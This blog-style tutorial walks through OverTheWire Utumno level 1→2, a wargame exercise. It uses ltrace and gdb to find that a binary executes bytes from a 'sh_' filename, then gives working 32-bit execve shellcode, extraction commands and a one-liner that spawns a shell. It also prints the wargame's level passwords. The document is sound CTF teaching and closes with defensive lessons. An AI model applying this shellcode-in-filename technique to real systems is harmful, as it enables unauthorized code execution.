---
title: "OverTheWire Utumno — Level 1 → 2"
description: "A step by step tutorial for OverTheWire Utumno Level 1 → 2."
pubDate: "2024-12-18"
slug: "overTheWire-Utumno-Level-1-to-2"
category: "Reverse Engineering"
series: "utumno"
seriesOrder: 2
difficulty: "Advanced"
tags: ["overthewire", "reverse-engineering", "pwn", "shellcode", "ltrace-strace", "gdb", "xor"]
officialUrl: "https://overthewire.org/wargames/utumno/utumno2.html"
comments: true
readingTime: 5
---

## Login

Use the password from **Level 0 → 1**:

```bash
ssh utumno1@utumno.labs.overthewire.org -p 2227
# password: aathaeyiew
```

Then go to the game folder:

```bash
cd /utumno
```

---

## Task

Binary: **`/utumno/utumno1`**

* The program prints **no output**, with or without arguments.
* Dynamic tracing reveals it **opens a directory** you pass as an argument and **looks for a file whose name starts with `sh_`**.
* The interesting part: with a crafted `sh_...` filename, the program ends up **executing bytes from the filename** (leading to a segfault with long `A`s).
* Goal: craft a filename whose bytes are **valid shellcode**, then leverage it to spawn a shell and read the password for `utumno2`.

---

## Source Code & Under-the-Hood Analysis

No source is provided, so we combine `ltrace` (libc call sequence), `objdump -d -M intel /utumno/utumno1`, and `gdb` to map how the binary handles directory entries:

```text
  utumno1 <dir>
     │
     ├── opendir(<dir>) ──▶ repeated readdir() loop
     ├── strncmp("sh_", entry->d_name, 3) == 0 ?
     │         │
     │         ▼  (match found!)
     └── run(&entry->d_name[3])
               └── pushes pointer to filename suffix onto stack & executes ret
                   ──▶ CPU fetches instructions directly from heap dirent buffer!
```

* **POSIX filename constraints:** On Linux ext4/tmpfs filesystems, filenames can contain any raw byte **except** `0x00` (C string NUL terminator) and `0x2f` (`'/'`, path separator)! That single constraint is the entire puzzle of Utumno 1: you cannot embed `/bin/sh` literally inside the filename because `'/'` (`0x2f`) is illegal in a single directory entry name.
* **Why the `./code` symlink trick is so clean:** Pushing `"code"` (`0x65646f63`) avoids both `0x00` and `0x2f` completely! Passing `"code"` directly to `execve()` resolves the file in the current working directory (`/tmp/ax/code`), which we point to `/bin/sh` via `ln -s /bin/sh /tmp/ax/code`.
* **Why `run()` transfers execution into `d_name`:** Inspecting `disas run` in `gdb` shows it pushes the pointer to `entry->d_name + 3` (on the heap allocated by `opendir()`) and executes `ret`, turning the data bytes of the directory entry name into the instruction stream on a lab host with executable heap pages (`READ_IMPLIES_EXEC`).
* **Companion static checks:** Use `readelf -l /utumno/utumno1 | grep GNU_STACK` to inspect page permissions, and `ndisasm -b32` on your assembled object to verify zero `0x00` and zero `0x2f` bytes before touching the filename on disk.

---

## Exploitation Steps

### 1) Trace the binary to understand behavior

```bash
ltrace ./utumno1 123
# opendir("123") = 0  ; not a directory → exit(1)

mkdir -p /tmp/ax
ltrace ./utumno1 /tmp/ax
# opendir("/tmp/ax") = 0x804a008
# readdir(...)      → ".", then ".."
# strncmp("sh_", ".", 3)  = 69
# strncmp("sh_", "..", 3) = 69
# readdir(...) → 0 (end)
```

Conclusion: it scans the directory and wants entries beginning with `sh_`.

---

### 2) Create a candidate filename and observe the crash

```bash
cd /tmp/ax
touch sh_AAAAAAAAAAAAAAAA
/utumno/utumno1 /tmp/ax
# Segmentation fault  ✅
```

A crash on long input is promising—likely EIP control via the filename bytes.

---

### 3) Confirm control flow with `gdb`

```bash
gdb -q /utumno/utumno1
(gdb) set disassembly-flavor intel
(gdb) disas run
# ... run() ends in a 'ret'

(gdb) break *run+25         # place a bp right before returning
(gdb) run /tmp/ax           # run against our directory

# Breakpoint hits:
(gdb) x/x $esp
# 0xffffd678: 0x0804a032      ← return target pulled from stack
(gdb) x/x 0x0804a032
# 0x804a032: 0x41414141       ← 'A' 'A' 'A' 'A'
```

The return target contains our **filename bytes** (`0x41` = `'A'`). That means the program later **returns into** our controllable buffer—so anything after `sh_` can be **executed as code**.

---

### 4) Plan the payload

We’ll place a **short `execve("./code", NULL, NULL)` shellcode** in the filename (after `sh_`). Then we’ll create a symlink named **`code`** that points to `/bin/sh`. When the program “returns into” our bytes, it runs our shellcode → executes `./code` → spawns `/bin/sh` under the target user.

Minimal assembly (NASM, 32-bit):

```asm
global _start
section .text
_start:
    xor eax, eax
    push eax
    push 0x65646f63     ; "code"
    mov ebx, esp        ; ebx = "./code"
    push eax
    mov edx, esp        ; edx = NULL (envp)
    push ebx
    mov ecx, esp        ; ecx = &("./code"), argv = ["code", NULL]
    mov al, 0xb         ; sys_execve
    int 0x80
```

---

### 5) Build, extract shellcode bytes, and stage the directory

```bash
# assemble & link
nasm -f elf32 shell.asm
ld -m elf_i386 -s -o shell shell.o

# extract shellcode bytes from object
objdump -d ./shell.o | grep '[0-9a-f]:' | grep -v 'file' \
 | cut -f2 -d: | cut -f1-6 -d' ' | tr -s ' ' | tr '\t' ' ' \
 | sed 's/ $//g' | sed 's/ /\\x/g' | paste -d '' -s | sed 's/^/"/' | sed 's/$/"/g'

# Example output:
# "\x31\xc0\x50\x68\x63\x6f\x64\x65\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80"
```

Create the **filename** embedding shellcode after `sh_`, and create the **symlink**:

```bash
touch sh_$(python -c "print '\x31\xc0\x50\x68\x63\x6f\x64\x65\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80'")
ln -s /bin/sh /tmp/ax/code
```

---

### 6) Get the shell and read the password

```bash
/utumno/utumno1 `pwd`
$ whoami
utumno2
$ cat /etc/utumno_pass/utumno2
ceewaceiph
```

Boom—code execution via filename-controlled bytes.

---

## Password

From my run:

```
ceewaceiph
```

---

## Quick One-liner

```bash
cd /tmp && mkdir -p ax && cd ax && \
python - <<'PY'
sc = "\x31\xc0\x50\x68\x63\x6f\x64\x65\x89\xe3\x50\x89\xe2\x53\x89\xe1\xb0\x0b\xcd\x80"
import os
open("sh_"+sc, "wb").close()
PY
ln -sf /bin/sh code && /utumno/utumno1 `pwd` && whoami && cat /etc/utumno_pass/utumno2
```

---

## Troubleshooting

* **No segfault on `sh_...`?** Ensure you’re passing a **directory path** to the program and that the directory contains a filename **starting with `sh_`** followed by enough bytes.
* **GDB shows no `0x41414141`?** Your `sh_` filename may be too short; make it longer to influence the return target.
* **Shellcode not executing?**

  * Verify you didn’t include bad bytes that get mangled.
  * Make sure `code` symlink exists and points to `/bin/sh`.
  * Consider NOP sled or alignment if your environment differs.
* **Architecture mismatch on build tools?** Use 32-bit flags (`-m32`) and 32-bit NASM target (`-f elf32`). All binaries here are **32-bit**.
* **Watch out for `0x2f` (`'/'`) bytes:** If a customized instruction sequence contains byte `0x2f`, `touch` / `open()` will interpret it as a subdirectory separator and fail with `No such file or directory`. Always verify your extracted bytes contain neither `\x00` nor `\x2f`.

---

## Defensive Takeaway: Untrusted Filesystem Metadata & `W^X`

Two classic security lessons stand out here:
1. **Filesystem names are arbitrary untrusted byte strings:** On POSIX systems, filenames are not guaranteed to be ASCII or printable—they can hold nearly any non-NUL, non-slash byte sequence. Programs that parse directory listings should never pass `d_name` unsafely to shells, format strings, or low-level memory operations.
2. **Hardware `NX` (`W^X`) breaks heap execution completely:** `opendir()` allocates its `DIR` / `dirent` buffer on the heap (`malloc`). On modern Linux distributions compiled with `-z noexecstack` and hardware NX enabled, attempting to execute bytes residing in heap memory immediately terminates the process with `SIGSEGV` regardless of what a filename contains.

---

**Congrats 🎉** You exploited **return-to-filename shellcode** by abusing how the program processes directory entries—clean and elegant!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
